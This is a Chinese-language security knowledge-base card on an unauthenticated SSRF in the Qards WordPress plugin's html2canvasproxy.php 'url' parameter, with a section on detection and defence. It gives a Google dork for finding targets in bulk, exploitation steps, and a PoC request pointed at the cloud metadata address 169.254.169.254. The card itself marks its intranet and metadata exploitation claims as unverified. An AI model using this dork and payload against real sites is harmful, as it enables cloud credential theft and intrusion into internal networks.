---
id: web-generic-ssrf-qards-wordpress-html2canvasproxy-url
title: Qards WordPress 插件 html2canvasproxy.php 的 url 参数未过滤：未授权代理任意 URL 的 SSRF
type: scenario
domain: web
path: web/generic/ssrf
technique: qards-wordpress-html2canvasproxy-url-ssrf
tags:
- wordpress
- plugin
- ssrf
- qards
- html2canvas
- unauthenticated
- dork
cve: []
severity: medium
confidence: low
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1367
  verified_at: '2026-12-18T15:58:00+08:00'
  notes: 已对照原文核对：html2canvasproxy.php 的 url 参数、dork inurl:wp-content/plugins/qards 及 2,610 条结果（图 05）与原文一致；原文仅演示 url=http://google.com，未给出内网利用与回显细节，卡片已标 confidence low，属保留未验证点。
url: /docs/web/generic/ssrf/web-generic-ssrf-qards-wordpress-html2canvasproxy-url/
draft: false
kb_aliases:
- Qards SSRF
- Qards html2canvasproxy SSRF
- WordPress Qards 插件 SSRF
- html2canvasproxy.php url SSRF
- html2canvas 代理型 SSRF
---

## 一句话结论

WordPress 插件 Qards 暴露的 `wp-content/plugins/qards/html2canvasproxy.php` 接受 `url` 参数并代替请求方去抓取该 URL（html2canvas 截图代理），未做目标校验，未授权即可让站点服务器请求任意地址（SSRF）。

## 原理

- Qards 的页面构建功能用 html2canvas 把页面/元素渲染成图片；跨域场景下它通过同插件的 `html2canvasproxy.php` 代理去抓取目标页面资源，`url` 参数由调用方给出。
- 该代理直接请求 `url` 指向的地址并把结果返回给调用者，没有限制协议（http/https）与目标地址（回环、私网、云元数据），因此是典型的代理型 SSRF。
- 插件目录中的 PHP 文件可被直接访问，不经过 WordPress 登录/权限校验（未授权）。
- 用 `inurl:wp-content/plugins/qards` 可在公网搜索引擎批量发现装载插件的站点（文中示例约 2,610 条结果）。

## 触发条件

- 目标 WordPress 安装 Qards 插件且 `html2canvasproxy.php` 可访问。
- 代理端点对 `url` 参数不做来源与目标校验。
- 需要确认响应是否回显（代理可能返回抓取到的内容，也可能只返回图片化结果）；不回显时至少可做盲 SSRF 探测。

## 利用步骤

1. 发现：`inurl:wp-content/plugins/qards` 或直接请求 `/wp-content/plugins/qards/html2canvasproxy.php`。
2. 验证：`?url=https://<canary>/` 看服务端回连；`?url=http://google.com` 看是否回显抓取内容。
3. 利用：把 `url` 指向内网地址/云元数据 `http://169.254.169.254/latest/meta-data/`，或对内网端口做扫描。
4. 视回显情况外带数据（回显响应，或通过响应长度/时间侧信道）。

## PoC

```
GET /wp-content/plugins/qards/html2canvasproxy.php?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1
Host: <target>
```

Dork：`inurl:wp-content/plugins/qards`

## 变体与关联

- 变体：`url` 指向内网服务（Redis/内部 API/管理面板）或云元数据；若限制 HTTPS，可尝试 http 内网地址或 302 跳转。
- 关联：同类 WordPress 插件 SSRF —— [[web-generic-ssrf-jsmol2wp-wordpress-plugin-query-ssrf-wp-config]]。
- 边界：插件已停用/删除、代理端点有鉴权或 WAF、服务器无出网。

## 检测与防御

- 停用/删除 Qards 插件。
- 对代理端点的 url 参数做白名单与私网地址拦截；要求登录并校验 nonce/权限。
- 检测：`html2canvasproxy.php` 请求中 url 指向内网/元数据地址；插件目录出现异常访问。
